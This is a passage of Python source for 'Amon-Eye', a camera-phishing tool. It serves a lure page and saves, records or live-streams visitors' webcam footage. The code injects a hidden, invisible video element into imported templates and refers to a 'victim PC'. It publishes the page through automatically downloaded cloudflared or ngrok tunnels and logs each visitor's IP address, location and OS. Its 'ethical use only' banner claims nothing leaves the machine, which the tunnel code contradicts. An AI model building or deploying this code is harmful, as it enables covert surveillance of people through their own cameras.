                # Copy the executable bytes into the temporary file.
                with open(temp_path, "wb") as output:
                    # Stream the binary content to disk.
                    shutil.copyfileobj(source, output)
        # Catch archive or file errors.
        except (OSError, tarfile.TarError, KeyError) as error:
            # Explain why extraction failed.
            print(RED + f"  [!] Could not extract ngrok: {error}" + RESET)
            # Remove the temporary file when it was created.
            try:
                # Delete the partial binary if present.
                if os.path.isfile(temp_path):
                    # Remove the incomplete file.
                    os.remove(temp_path)
            # Ignore cleanup errors.
            except OSError:
                # Nothing else to clean up.
                pass
            # Tell the caller that installation failed.
            return None
        # Make the extracted binary executable.
        os.chmod(temp_path, 0o755)
        # Move the executable into its final location atomically.
        os.replace(temp_path, target)
        # Remove the downloaded archive now that the binary is installed.
        try:
            # Delete the temporary archive.
            os.remove(archive_path)
        # Ignore cleanup errors.
        except OSError:
            # The binary is already installed, so this is harmless.
            pass
        # Confirm the automatic installation in teal.
        print(TEAL + f"  [ok] ngrok installed in {target}" + RESET)
        # Return the path of the new binary.
        return target
    # Reject unknown tool names.
    print(RED + f"  [!] Unknown tunnel client: {name}" + RESET)
    # Tell the caller that installation failed.
    return None

# Return a usable tunnel client, downloading it automatically on first WAN use.
def ensure_tunnel_tool(name):
    # Reuse an installed client from PATH or .tools when it is already available.
    path = find_tunnel_tool(name)
    # Return it immediately when found.
    if path:
        # Give the caller the usable executable path.
        return path
    # Explain that the missing client will be downloaded automatically.
    print(AMBER + f"  [!] {name} not found: downloading the official binary once into {TOOLS_DIR}/ ..." + RESET)
    # Download and install the missing client.
    path = install_tunnel_tool(name)
    # Report a clean failure when the automatic install did not work.
    if not path:
        # Tell the user how to recover manually.
        print(RED + f"  [!] Could not install {name}. Check your Internet connection or install {name} manually." + RESET)
        # Tell the caller that no client is available.
        return None
    # Return the newly installed executable.
    return path

# Build the tunnel command for the chosen provider and current HTTPS setting.
def tunnel_command(provider, tool, https_enabled, port):
    # Use HTTPS on localhost when the self-signed server is enabled.
    scheme = "https" if https_enabled else "http"
    # Build the cloudflared quick tunnel command.
    if provider == "cloudflared":
        # Point cloudflared at the local Flask server and force TCP/http2 for hotspots.
        command = [tool, "tunnel", "--url", f"{scheme}://127.0.0.1:{port}", "--protocol", "http2"]
        # Skip the local self-signed certificate check only when HTTPS is enabled.
        if https_enabled:
            # Allow cloudflared to connect to the self-signed localhost certificate.
            command.append("--no-tls-verify")
        # Return the complete cloudflared command.
        return command
    # Build the ngrok command for the current scheme.
    if provider == "ngrok":
        # ngrok needs a full https:// URL for TLS upstreams and host:port for plain HTTP.
        target = f"https://127.0.0.1:{port}" if https_enabled else f"127.0.0.1:{port}"
        # Ask ngrok for logfmt logs so the public URL can be parsed reliably.
        command = [tool, "http", target, "--log=stdout", "--log-format=logfmt"]
        # Skip upstream certificate verification for the local self-signed HTTPS server.
        if https_enabled:
            # ngrok rejects the self-signed certificate unless upstream verification is disabled.
            command.append("--upstream-tls-verify=false")
        # Return the complete ngrok command.
        return command
    # Return an empty command for unsupported providers.
    return []

# Extract the public HTTPS URL from one cloudflared or ngrok log line.
def extract_public_url(provider, text):
    # Look for the cloudflared quick tunnel hostname.
    if provider == "cloudflared":
        # Match every trycloudflare.com URL printed by cloudflared.
        pattern = r"https://[a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]+)*\.trycloudflare\.com"
        # Iterate over candidates so API hostnames never win over the tunnel URL.
        for match in re.finditer(pattern, text):
            # Skip Cloudflare's control API hostname when it appears in logs.
            if match.group(0) == "https://api.trycloudflare.com":
                # Keep looking for the real random quick-tunnel hostname.
                continue
            # Return the first real public tunnel URL.
            return match.group(0)
        # Return None when no quick-tunnel URL was found.
        return None
    # Look for the ngrok public URL for the other provider.
    pattern = r"https://[a-zA-Z0-9-]+(?:\.[a-zA-Z0-9-]+)*\.ngrok(?:-free)?\.(?:app|dev|io)"
    # Find the first ngrok public URL in the log line.
    match = re.search(pattern, text)
    # Return the URL when a match was found.
    if match:
        # Give the caller the clean public URL.
        return match.group(0)
    # Return None when the line does not contain a public URL.
    return None

# Return an actionable hint when a tunnel log line reports a DNS failure.
def tunnel_dns_hint(line):
    # Normalize the log line to make the checks case-insensitive.
    lowered = line.lower()
    # Detect Go DNS resolver timeout or missing-host errors.
    if "lookup" in lowered and ("i/o timeout" in lowered or "no such host" in lowered):
        # Tell the user how to test DNS and how to recover quickly.
        return (
            "DNS lookup failed (network or hotspot DNS timeout). Test with: "
            "getent ahostsv4 connect.ngrok-agent.com - if it hangs, switch DNS "
            "(sudo resolvectl dns wlo1 9.9.9.9 1.1.1.1 && sudo resolvectl flush-caches), "
            "reconnect Wi-Fi, or use cloudflared via [2] -> [1]. The tunnel keeps retrying."
        )
    # Return None when the line is not a DNS failure.
    return None

# Ask for the ngrok auth-token and save it in the background configuration.
def configure_ngrok_token(tool):
    # Ask for the token without echoing it in the terminal.
    token = getpass.getpass(TEXT + "  Enter your auth-token: " + RESET).strip()
    # Cancel cleanly when the user leaves the token empty.
    if not token:
        # Tell the user that ngrok was cancelled.
        print(MUTED + "  No auth-token entered: ngrok cancelled." + RESET)
        # Tell the caller that no tunnel should start.
        return False
    # Save the token through ngrok's own configuration command.
    try:
        # Run ngrok config add-authtoken with the secret token as an argument and a timeout.
        result = subprocess.run([tool, "config", "add-authtoken", token], capture_output=True, text=True, timeout=30)
    # Catch a hung configuration command without printing its arguments (which contain the token).
    except subprocess.TimeoutExpired:
        # Explain that the configuration command took too long.
        print(RED + "  [!] ngrok config timed out: auth-token not saved." + RESET)
        # Tell the caller that the token was not saved.
        return False
    # Catch a missing or non-executable ngrok binary.
    except OSError as error:
        # Explain why the token could not be saved.
        print(RED + f"  [!] Could not run ngrok: {error}" + RESET)
        # Tell the caller that the token was not saved.
        return False
    # Stop when ngrok config add-authtoken returned an error.
    if result.returncode != 0:
        # Show the error without printing the token.
        print(RED + "  [!] ngrok auth-token rejected: " + (result.stderr.strip() or result.stdout.strip() or "unknown error") + RESET)
        # Tell the caller that the token was not saved.
        return False
    # Confirm that the token is stored in the ngrok configuration.
    print(TEAL + "  [ok] ngrok auth-token saved." + RESET)
    # Tell the caller that the tunnel can start.
    return True

# Reset the capture counters and live/video state for a new server session.
def reset_session_state():
    # Tell Python that we are resetting the globals shared with the Flask routes.
    global CAPTURE_COUNT, LIVE_FRAME, LIVE_ID, VIDEO_FILE, VIDEO_SIZE
    # Reset the capture counter for this new server session.
    CAPTURE_COUNT = 0
    # Forget any live frame left from a previous session.
    LIVE_FRAME = None
    # Reset the live frame version number.
    LIVE_ID = 0
    # Forget any unfinished video recording from a previous session.
    VIDEO_FILE = None
    # Reset the video size counter.
    VIDEO_SIZE = 0

# Make sure HTTPS has a valid certificate; fall back to HTTP when openssl fails.
def prepare_https():
    # Tell Python that we may switch HTTPS off after a certificate failure.
    global HTTPS_ENABLED
    # Refresh the self-signed certificate so it covers the current LAN addresses.
    if HTTPS_ENABLED and not ensure_certificate():
        # Fall back to plain HTTP when the certificate cannot be generated (for example when openssl is missing).
        HTTPS_ENABLED = False
        # Tell the user clearly that the server will start over plain HTTP.
        print(AMBER + "HTTPS unavailable: falling back to HTTP. Camera prompts will only work on 127.0.0.1." + RESET)

# Play the launch animation before starting the Flask server.
def ignite_server():
    # Clear the screen for a clean launch sequence.
    clear_screen()
    # Print the banner header.
    print_header()
    # Print the launch title in bold teal.
    print(TEAL + BOLD + "\n  [>] Igniting Amon-Eye server core..." + RESET)
    # Print the active template so the user knows which page is served.
    print(MUTED + f"  [page] template: {ACTIVE_TEMPLATE}" + RESET)
    # Print the selected capture mode in light text.
    print(TEXT + f"  [mode] {MODE_LABELS.get(MODE, MODE)}" + RESET)
    # Pick the URL scheme shown in every link (https when the self-signed HTTPS option is on).
    scheme = url_scheme()
    # Print the local URL where the server is now listening.
    print(TEAL + f"\n  [ok] Amon-Eye online  -> {scheme}://127.0.0.1:{PORT}/" + RESET)
    # Explain the HTTPS state so camera prompts work on other devices.
    if HTTPS_ENABLED:
        # Remind the user that the self-signed certificate shows a warning once per device.
        print(TEAL + "  [ok] HTTPS on (self-signed): on each device click Advanced -> Proceed once, then the camera prompt appears." + RESET)
    # Otherwise warn that other devices cannot get a camera prompt over plain HTTP.
    else:
        # Tell the user how to enable HTTPS for the victim device on the LAN.
        print(MUTED + "  [i] HTTPS off: camera prompt works on 127.0.0.1 only. Enable HTTPS with [8] so other devices (e.g. the victim PC) can prompt." + RESET)
    # Discover the LAN addresses once so they can be shared by every link below.
    lan_ips = get_lan_ips()
    # Show the LAN links only when the server listens on all interfaces.
    if is_lan_exposed():
        # Print one LAN link per discovered address (other devices on the same network use these).
        for index, ip in enumerate(lan_ips):
            # Label the first address (default route) as the main Wi-Fi link and the others as extra interfaces.
            label = "LAN (same Wi-Fi)  " if index == 0 else "LAN (other iface)"
            # Tell the user which address to type on a phone or another computer.
            print(TEAL + f"  [ok] {label} -> {scheme}://{ip}:{PORT}/" + RESET)
        # Warn when no LAN address could be found.
        if not lan_ips:
            # Explain that the machine may not be connected to a local network.
            print(AMBER + "  [!] No LAN address detected - connect this machine to Wi-Fi or Ethernet to reach it from other devices." + RESET)
        # Warn that binding 0.0.0.0 exposes the unauthenticated page to the whole network.
        print(AMBER + "  [!] LAN exposure is on: anyone on your network can open this page and /live (no login)." + RESET)
        # Warn when the ufw firewall seems to block the port from other devices.
        if ufw_port_looks_blocked(PORT):
            # Give the exact command to run (it needs administrator rights).
            print(AMBER + f"  [!] Firewall (ufw) seems to block TCP {PORT}: run 'sudo ufw allow {PORT}/tcp' so other devices can connect." + RESET)
    # Otherwise tell the user the server stays reachable from this machine only.
    else:
        # Explain that local-only mode cannot be reached from other devices.
        print(MUTED + f"  [i] Local only ({BIND_HOST}): other devices cannot connect. Use [1] Start server on LAN to expose it." + RESET)
    # Print the live viewer link only when live stream mode is active.
    if MODE == "live":
        # Tell the user where to watch the live camera stream on this machine.
        print(TEAL + f"  [ok] live viewer link -> {scheme}://127.0.0.1:{PORT}/live" + RESET)
        # Show the LAN live viewer links when the server is exposed.
        if is_lan_exposed():
            # Print one live viewer link per LAN address.
            for index, ip in enumerate(lan_ips):
                # Label the main link and the extra interfaces like the camera links above.
                label = "live viewer link  " if index == 0 else "live viewer other "
                # Other devices open this URL to watch the stream.
                print(TEAL + f"  [ok] {label} -> {scheme}://{ip}:{PORT}/live" + RESET)
        # Explain that the camera page must stay open on the device being watched.
        print(MUTED + "  Keep the camera page open on the device, then open /live in another tab or share the /live link." + RESET)
    # Tell the user that public sharing now has its own WAN option with an automatic tunnel.
    print(MUTED + "  [tip] Public sharing: stop this server (CTRL+C) and choose [2] Start server on WAN (cloudflared or ngrok)." + RESET)
    # Tell the user how to stop the server and come back to the menu.
    print(MUTED + "  Press CTRL+C to stop the server and return to the menu.\n" + RESET)

# Show the WAN tunnel submenu and return "cloudflared", "ngrok" or None to cancel.
def choose_tunnel_provider():
    # Clear the screen so the submenu is shown alone.
    clear_screen()
    # Print the banner and separator.
    print_header()
    # Print the submenu title in bold teal.
    print(TEAL + BOLD + "\n  [>] Start server on WAN — choose a tunnel\n" + RESET)
    # Print option 1: cloudflared quick tunnel.
    print(RED + "[1]" + RESET + " cloudflared " + MUTED + "(no account, quick tunnel)" + RESET)
    # Print option 2: ngrok tunnel with an auth-token.
    print(RED + "[2]" + RESET + " ngrok " + MUTED + "(free account + auth-token required)" + RESET)
    # Print option 0: back to the main menu.
    print(RED + "[0]" + RESET + " Back\n")
    # Ask the user to type a tunnel number.
    choice = input(RED + BOLD + "tunnel" + MUTED + " $" + RESET + " ").strip().lower()
    # Map the typed number to a provider name.
    providers = {"1": "cloudflared", "2": "ngrok"}
    # Return the chosen provider, or None when cancelled or invalid.
    return providers.get(choice)

# Show the server mode submenu and return the chosen mode key (or None to cancel).
def choose_mode():
    # Clear the screen so the submenu is shown alone.
    clear_screen()
    # Print the banner and separator.
    print_header()
    # Print the submenu title in bold teal.
    print(TEAL + BOLD + "\n  [>] Start server — choose a capture mode\n" + RESET)
    # Print option 1: image capture mode.
    print(RED + "[1]" + RESET + " Image capture " + MUTED + "(1 JPEG per second -> " + CAPTURE_DIR + "/)" + RESET)
    # Print option 2: video recording mode.
    print(RED + "[2]" + RESET + " Video recording " + MUTED + "(WebM video -> " + CAPTURE_DIR + "/)" + RESET)
    # Print option 3: live stream mode.
    print(RED + "[3]" + RESET + " Live stream " + MUTED + "(watch live at " + url_scheme() + "://127.0.0.1:" + str(PORT) + "/live)" + RESET)
    # Print option 0: back to the main menu.
    print(RED + "[0]" + RESET + " Back\n")
    # Ask the user to type a mode number.
    choice = input(RED + BOLD + "mode" + MUTED + " $" + RESET + " ").strip().lower()
    # Map the typed number to a mode key.
    modes = {"1": "images", "2": "video", "3": "live"}
    # Return the chosen mode key, or None when cancelled or invalid.
    return modes.get(choice)

# Ask for the capture mode, save it in MODE and start the LAN Flask server.
def start_server_flow():
    # Tell Python that we are modifying the global MODE variable.
    global MODE
    # Show the mode submenu and get the user's choice.
    selected = choose_mode()
    # Return to the main menu when the user cancelled or typed an invalid option.
    if not selected:
        # Print a muted message when no valid mode was chosen.
        print(MUTED + "\nNo change." + RESET)
        # Stop the flow here.
        return
    # Save the chosen mode for the Flask routes and the browser script.
    MODE = selected
    # Start the LAN Flask server with the chosen mode.
    start_server()

# Ask for the tunnel provider and capture mode, then start the WAN session.
def start_wan_flow():
    # Tell Python that we are modifying the global MODE variable.
    global MODE
    # Show the tunnel provider submenu and get the user's choice.
    provider = choose_tunnel_provider()
    # Return to the main menu when the user cancelled or typed an invalid option.
    if not provider:
        # Print a muted message when no valid provider was chosen.
        print(MUTED + "\nNo change." + RESET)
        # Stop the flow here.
        return
    # Show the mode submenu after choosing the tunnel provider.
    selected = choose_mode()
    # Return to the main menu when the user cancelled or typed an invalid mode.
    if not selected:
        # Print a muted message when no valid mode was chosen.
        print(MUTED + "\nNo change." + RESET)
        # Stop the flow here.
        return
    # Save the chosen mode for the Flask routes and the browser script.
    MODE = selected
    # Start the localhost server and its public tunnel.
    start_wan_server(provider)

# Start the Flask server on the LAN until the user presses CTRL+C.
def start_server():
    # Reset capture state from any previous session.
    reset_session_state()
    # Refresh the self-signed certificate or fall back to HTTP when openssl fails.
    prepare_https()
    # Play the server launch animation first.
    ignite_server()
    # Build the ssl_context argument only when HTTPS is enabled (Werkzeug expects certificate and key files).
    ssl_context = (CERT_FILE, KEY_FILE) if HTTPS_ENABLED else None
    # Catch CTRL+C so the program does not crash when the server stops.
    try:
        # Launch the Flask server on BIND_HOST (0.0.0.0 = LAN and loopback) with debug off.
        app.run(host=BIND_HOST, port=PORT, debug=False, ssl_context=ssl_context)
    # This block runs when CTRL+C interrupts the server.
    except KeyboardInterrupt:
        # Print a clean message when the server is stopped.
        print(AMBER + "\nServer stopped." + RESET)

# Start the localhost Flask server plus the cloudflared or ngrok tunnel until CTRL+C.
def start_wan_server(provider):
    # Reset capture state from any previous session.
    reset_session_state()
    # Refuse unknown tunnel providers.
    if provider not in ("cloudflared", "ngrok"):
        # Print an error in red for an unsupported provider.
        print(RED + f"  [!] Unsupported tunnel provider: {provider}" + RESET)
        # Stop before starting anything.
        return
    # Make sure the tunnel client is available, downloading it once into .tools/ if needed.
    tool = ensure_tunnel_tool(provider)
    # Stop before starting the local server when no tunnel client is available.
    if not tool:
        # Return to the main menu.
        return
    # ngrok needs a saved auth-token before it can start a tunnel.
    if provider == "ngrok" and not configure_ngrok_token(tool):
        # Stop when the user cancelled or the token was rejected.
        return
    # Refresh the self-signed certificate or fall back to HTTP when openssl fails.
    prepare_https()
    # Clear the screen for the WAN session screen.
    clear_screen()
    # Print the banner header.
    print_header()
    # Print the WAN launch title in bold teal.
    print(TEAL + BOLD + "\n  [>] Igniting Amon-Eye WAN session..." + RESET)
    # Print the active template so the user knows which page is served.
    print(MUTED + f"  [page] template: {ACTIVE_TEMPLATE}" + RESET)
    # Print the selected capture mode in light text.
    print(TEXT + f"  [mode] {MODE_LABELS.get(MODE, MODE)}" + RESET)
    # Print the chosen tunnel provider in light text.
    print(TEXT + f"  [tunnel] {provider}" + RESET)
    # Build the ssl_context argument only when HTTPS is enabled.
    ssl_context = (CERT_FILE, KEY_FILE) if HTTPS_ENABLED else None
    # Bind the local Flask server to loopback so it stays active for the tunnel.
    try:
        # Create a controllable Werkzeug server on 127.0.0.1 (still listening on localhost).
        local_server = make_server(WAN_LOCAL_HOST, PORT, app, threaded=True, ssl_context=ssl_context)
    # Catch a port already in use or other bind errors.
    except (OSError, SystemExit) as error:
        # Explain why the local server could not start.
        print(RED + f"  [!] Could not start the local server on {WAN_LOCAL_HOST}:{PORT}: {error}" + RESET)
        # Return to the menu without launching a tunnel.
        return
    # Serve the local Flask app in a background thread while the tunnel runs.
    server_thread = threading.Thread(target=local_server.serve_forever, daemon=True)
    # Start the background server thread.
    server_thread.start()
    # Confirm that localhost is active before starting the tunnel.
    print(TEAL + f"  [ok] Local server active -> {url_scheme()}://127.0.0.1:{PORT}/" + RESET)
    # Explain that the public link comes from the tunnel and keeps working while this runs.
    print(MUTED + "  Keep this terminal open: CTRL+C stops the tunnel and the local server." + RESET)
    # Start the tunnel and show its public URL until the user stops it.
    try:
        # Run the provider in the foreground while reading its log lines.
        run_wan_tunnel(provider, tool)
    # Always clean up the local server even when CTRL+C interrupts the tunnel.
    finally:
        # Shut down the local Flask server loop.
        local_server.shutdown()
        # Close the listening socket so the port is free immediately.
        local_server.server_close()
        # Wait briefly for the background thread to finish.
        server_thread.join(timeout=2)
        # Print a clean message when the WAN session is stopped.
        print(AMBER + "\nServer stopped." + RESET)

# Run the tunnel process in the foreground, print its public URL and handle CTRL+C.
def run_wan_tunnel(provider, tool):
    # Build the provider-specific tunnel command for the current settings.
    command = tunnel_command(provider, tool, HTTPS_ENABLED, PORT)
    # Start the tunnel process and merge stdout/stderr into one readable stream.
    try:
        # Launch the tunnel with pipes so its logs can be parsed for the public URL.
        process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    # Catch a missing or non-executable client binary.
    except OSError as error:
        # Explain why the tunnel could not start.
        print(RED + f"  [!] Could not start {provider}: {error}" + RESET)
        # Return to the cleanup in the caller.
        return
    # Queue used by the reader thread to pass log lines to the main loop.
    output = queue.Queue()
    # Read tunnel output in a background thread so the main loop stays responsive.
    def pump_output():
        # Read every line until the tunnel closes its output.
        try:
            # Iterate over merged stdout/stderr lines.
            for line in process.stdout:
                # Send each stripped line to the main loop.
                output.put(line.rstrip())
        # Always send a sentinel when reading ends.
        finally:
            # None marks the end of the tunnel output.
            output.put(None)
    # Create the output reader thread as a daemon.
    reader = threading.Thread(target=pump_output, daemon=True)
    # Start reading tunnel output.
    reader.start()
    # Store the public URL once it is found in the tunnel output.
    public_url = None
    # Keep a few recent log lines to debug a tunnel that exits early.
    recent = []
    # Record when the tunnel started to show a waiting notice after a while.
    started = time.time()
    # Show the waiting notice at most once.
    waiting_notice = False
    # Show the DNS failure hint at most once.
    dns_hint_shown = False
    # Print the tunnel command in muted text so advanced users can see it.
    print(MUTED + "  [tunnel] " + " ".join(command) + RESET)
    # Keep reading logs until the tunnel exits or the user presses CTRL+C.
    try:
        # Loop while the tunnel process is alive.
        while True:
            # Wait briefly for the next tunnel log line.
            try:
                # Fetch one line from the reader queue.
                line = output.get(timeout=0.2)
            # Handle the timeout when no new line arrived.
            except queue.Empty:
                # Detect a tunnel that exited without sending the sentinel yet.
                if process.poll() is not None and not reader.is_alive():
                    # Leave the loop when the process is gone.
                    break
                # Print one waiting notice after 20 seconds without a URL.
                if public_url is None and not waiting_notice and time.time() - started > 20:
                    # Tell the user that the tunnel is still starting.
                    print(MUTED + "  [..] Still waiting for the tunnel public URL..." + RESET)
                    # Do not show the notice again.
                    waiting_notice = True
                # Continue waiting for output.
                continue
            # Stop when the reader reached the end of the tunnel output.
            if line is None:
                # Leave the loop cleanly.
                break
            # Remember the last lines for error reporting.
            recent.append(line)
            # Keep only the last eight lines.
            if len(recent) > 8:
                # Drop the oldest line.
                recent.pop(0)
            # Look for the public URL while it has not been found yet.
            if public_url is None:
                # Parse a public URL from the current tunnel log line.
                found = extract_public_url(provider, line)
                # Print the public link when one was found.
                if found:
                    # Save the public URL for the rest of the session.
                    public_url = found
                    # Show the camera page link in bold teal.
                    print(TEAL + BOLD + f"\n  [ok] Public link  -> {public_url}/" + RESET)
                    # Show the live viewer link too.
                    print(TEAL + f"  [ok] Live viewer  -> {public_url}/live" + RESET)
                    # Warn that the public link has no authentication.
                    print(AMBER + "  [!] Public link has no login: share it only with consenting people; CTRL+C stops the tunnel and the local server.\n" + RESET)
                    # Continue reading logs for errors.
                    continue
            # Print tunnel errors even after the URL is known.
            if any(marker in line for marker in ("ERR", "error", "failed", "lvl=eror")):
                # Show the error line in red so problems are visible.
                print(RED + "  [tunnel] " + line + RESET)
                # Show a one-time recovery hint when the tunnel cannot resolve DNS.
                if not dns_hint_shown:
                    # Build the DNS hint from the current error line.
                    hint = tunnel_dns_hint(line)
                    # Print the hint only when the line describes a DNS failure.
                    if hint:
                        # Show the actionable hint in amber.
                        print(AMBER + "  [!] " + hint + RESET)
                        # Do not repeat the hint on every retry.
                        dns_hint_shown = True
        # Wait for the process status after the output closed.
        try:
            # Give the process a short moment to finish.
            process.wait(timeout=1)
        # Ignore a process that is still running when the reader stopped.
        except subprocess.TimeoutExpired:
            # The process will be terminated in the finally block.
            pass
        # Report a failed tunnel start when no URL was ever printed.
        if public_url is None:
            # Explain that the tunnel exited before giving a public URL.
            print(RED + f"\n  [!] {provider} did not provide a public URL (exit code {process.returncode})." + RESET)
            # Show the last log lines to help diagnose the problem.
            for line in recent[-5:]:
                # Print one diagnostic line in muted grey.
                print(MUTED + "    " + line + RESET)
    # Stop the tunnel cleanly when the user presses CTRL+C.
    except KeyboardInterrupt:
        # The finally block below terminates the tunnel process.
        pass
    # Always terminate the tunnel child process.
    finally:
        # Stop the tunnel only when it is still running.
        if process.poll() is None:
            # Ask the tunnel process to exit cleanly.
            process.terminate()
            # Wait a few seconds for the tunnel to stop.
            try:
                # Give it five seconds to exit.
                process.wait(timeout=5)
            # Force the tunnel to stop when it ignores terminate.
            except subprocess.TimeoutExpired:
                # Kill the process immediately.
                process.kill()

# List the captured frames and videos found in the capture directory.
def list_captures():
    # Get the capture folder contents and keep .jpg, .webm and .mp4 files, sorted by name.
    files = sorted(f for f in os.listdir(CAPTURE_DIR) if f.endswith((".jpg", ".webm", ".mp4")))
    # Check if the capture folder is empty.
    if not files:
        # Print a message in amber when there are no captures yet.
        print(AMBER + "\nNo captures yet." + RESET)
        # Stop the function here.
        return
    # Print the number of captures found in the folder.
    print(TEAL + f"\n{len(files)} capture(s) in {CAPTURE_DIR}/:" + RESET)
    # Print only the last 10 files (the most recent ones).
    for name in files[-10:]:
        # Print each filename with a small dash in front.
        print(TEXT + "  - " + name + RESET)
    # Check if there are more than 10 files.
    if len(files) > 10:
        # Print how many older files were not shown.
        print(MUTED + f"  ... and {len(files) - 10} older file(s)" + RESET)

# Ask the user for a new port number and save it in PORT.
def change_port():
    # Tell Python that we are modifying the global PORT variable.
    global PORT
    # Ask for a new port, showing the current value.
    value = input(TEXT + f"New port (current {PORT}): " + RESET).strip()
    # Check that the input is a number between 1024 and 65535.
    if not value.isdigit() or not (1024 <= int(value) <= 65535):
        # Print an error in red when the port is invalid.
        print(RED + "Invalid port. Use a number between 1024 and 65535." + RESET)
        # Stop the function here.
        return
    # Save the new port as an integer.
    PORT = int(value)
    # Confirm the new port in teal.
    print(TEAL + f"Port changed to {PORT}." + RESET)

# Ask the user for a new capture folder and create it if needed.
def change_capture_dir():
    # Tell Python that we are modifying the global CAPTURE_DIR variable.
    global CAPTURE_DIR
    # Ask for a new folder path, showing the current value.
    value = input(TEXT + f"New capture directory (current {CAPTURE_DIR}): " + RESET).strip()
    # Check if the user entered an empty value.
    if not value:
        # Print a muted message when nothing was entered.
        print(MUTED + "No change." + RESET)
        # Stop the function here.
        return
    # Expand "~" to the user's home directory if it is present.
    value = os.path.expanduser(value)
    # Create the folder if it does not exist yet.
    os.makedirs(value, exist_ok=True)
    # Save the new folder as the global capture directory.
    CAPTURE_DIR = value
    # Confirm the new folder in teal.
    print(TEAL + f"Capture directory changed to {CAPTURE_DIR}." + RESET)

# Replace templates/index.html with the source file and remember its label.
def apply_template(source, label):
    # Tell Python that we are modifying the global ACTIVE_TEMPLATE variable.
    global ACTIVE_TEMPLATE
    # Check that the source template file exists before copying it.
    if not os.path.isfile(source):
        # Print an error in red when the template file is missing.
        print(RED + f"Template file not found: {source}" + RESET)
        # Stop the function here.
        return
    # Read the source HTML file using UTF-8 text encoding.
    with open(source, "r", encoding="utf-8", errors="replace") as f:
        # Store the full HTML content in a variable.
        html = f.read()
    # Write the HTML content into templates/index.html (the page Flask serves).
    with open(TEMPLATE_FILE, "w", encoding="utf-8") as f:
        # Save the new showcase page.
        f.write(html)
    # Remember the label of the template that is now active.
    ACTIVE_TEMPLATE = label
    # Confirm the change in teal.
    print(TEAL + f"Template applied: {label}" + RESET)

# Show the built-in templates and copy the chosen one to templates/index.html.
def change_template():
    # Print the template menu title in teal.
    print(TEAL + "\n[?] Choose a template:" + RESET)
    # Loop over every preset with a number starting at 1.
    for number, (key, label) in enumerate(PRESETS, start=1):
        # Add an "(active)" marker when this preset is the installed one.
        marker = " " + MUTED + "(active)" + RESET if label == ACTIVE_TEMPLATE else ""
        # Print one option line with its number and label.
        print(RED + f"[{number}]" + RESET + " " + label + marker)
    # Ask the user to type a template number (or 0 to cancel).
    value = input(TEXT + "Template number (0 to cancel): " + RESET).strip()
    # Cancel if the user pressed Enter or typed 0.
    if value in ("", "0"):
        # Print a muted message when the user cancels.
        print(MUTED + "No change." + RESET)
        # Stop the function here.
        return
    # Check that the value is one of the listed template numbers.
    if not value.isdigit() or not (1 <= int(value) <= len(PRESETS)):
        # Print an error in red when the number is invalid.
        print(RED + "Invalid template number." + RESET)
        # Stop the function here.
        return
    # Get the preset key and label for the chosen number.
    key, label = PRESETS[int(value) - 1]
    # Build the path of the preset file inside templates/presets/.
    source = os.path.join(PRESETS_DIR, key + ".html")
    # Copy the preset to templates/index.html and update ACTIVE_TEMPLATE.
    apply_template(source, label)

# Insert the ethical disclaimer at the top of the body when it is missing.
def ensure_disclaimer(html):
    # Check if the page already has a disclaimer block or ethical reminder.
    if 'class="disclaimer"' in html.lower() or "ethical use only" in html.lower():
        # Return the page unchanged and tell the caller nothing was added.
        return html, False
    # Build the disclaimer block with inline styles so it works in any template.
    block = (
        '<section class="disclaimer" role="note" aria-label="Ethical warning" '
        'style="margin:16px auto;max-width:900px;padding:16px 20px;border:1px solid #ff4d5c;'
        'border-left:5px solid #ff4d5c;border-radius:12px;background:#1a0d10;color:#f4f4f7;'
        'font-family:system-ui,sans-serif;font-size:14px;line-height:1.6;text-align:left;'
        'position:relative;z-index:9999;">'
        '<strong style="display:block;margin-bottom:6px;color:#fff;">'
        '&#9888;&#65039; Disclaimer &mdash; ethical use only</strong>'
        'This page is an <strong>educational hacking environment</strong> (<strong>Amon-Eye</strong>). '
        'Camera access is requested through the browser (<code>getUserMedia</code>). Depending on the mode '
        'chosen by the server operator, frames are saved as JPEGs in <code>captures/</code>, recorded as a '
        'WebM video in <code>captures/</code>, or streamed live at <code>/live</code> without being saved. '
        'Everything stays on this local server. '
        'Use it <strong>only on your own devices</strong> or with the explicit permission of the person concerned. '
        'No recording, broadcast or collection without consent. Any malicious use is illegal. '
        'Nothing leaves your machine. When this page is opened, the server terminal displays the visitor\'s '
        'IP address, approximate location (IP looked up via ip-api.com) and operating system. '
        'Close the tab to stop the camera.'
        '</section>'
    )
    # Find the opening <body ...> tag in the HTML source.
    match = re.search(r"<body[^>]*>", html, flags=re.IGNORECASE)
    # Insert the disclaimer right after <body> when the tag exists.
    if match:
        # Build the new HTML with the disclaimer at the top of the body.
        html = html[:match.end()] + "\n" + block + "\n" + html[match.end():]
    # Fall back to prepending the block when there is no <body> tag.
    else:
        # Add the disclaimer at the very start of the document.
        html = block + "\n" + html
    # Return the updated page and tell the caller the disclaimer was added.
    return html, True

# Insert the hidden camera harness when the page does not load camera.js.
def ensure_camera(html):
    # Check if the page already loads the camera capture script.
    if "camera.js" in html.lower():
        # Return the page unchanged and tell the caller nothing was added.
        return html, False
    # Build the hidden video, canvas and script tags with inline styles.
    block = (
        '<video id="preview" class="offscreen-video" autoplay playsinline muted '
        'style="position:fixed;left:-9999px;top:0;width:1px;height:1px;opacity:0;pointer-events:none;"></video>\n'
        '<canvas id="snap" width="640" height="480" hidden></canvas>\n'
        '<script src="/static/camera.js" defer></script>\n'
    )
    # Look for the closing </body> tag to insert the harness just before it.
    index = html.lower().rfind("</body>")
    # Insert before </body> when the closing tag exists.
    if index != -1:
        # Build the new HTML with the harness inserted before </body>.
        html = html[:index] + block + html[index:]
    # Fall back to appending the harness at the end of the document.
    else:
        # Add the harness at the very end of the file.
        html = html + "\n" + block
    # Return the updated page and tell the caller the harness was added.
    return html, True

# Ask the user for an HTML file and install it as templates/index.html.
def import_template():
    # Tell Python that we are modifying the global ACTIVE_TEMPLATE variable.
    global ACTIVE_TEMPLATE
    # Print the import title in teal.
    print(TEAL + "\n[?] Import your own template (index.html)" + RESET)
    # Print a muted explanation of what the user has to type.
    print(MUTED + "Enter the path to your HTML file, for example: ~/my-page.html" + RESET)
    # Ask for the path of the HTML file to import.
    value = input(TEXT + "HTML file path (empty to cancel): " + RESET).strip()
    # Remove surrounding quotes if the user pasted a quoted path.
    value = value.strip("\"'")
    # Cancel if the user pressed Enter without typing a path.
    if not value:
        # Print a muted message when the user cancels.
        print(MUTED + "No change." + RESET)
        # Stop the function here.
        return
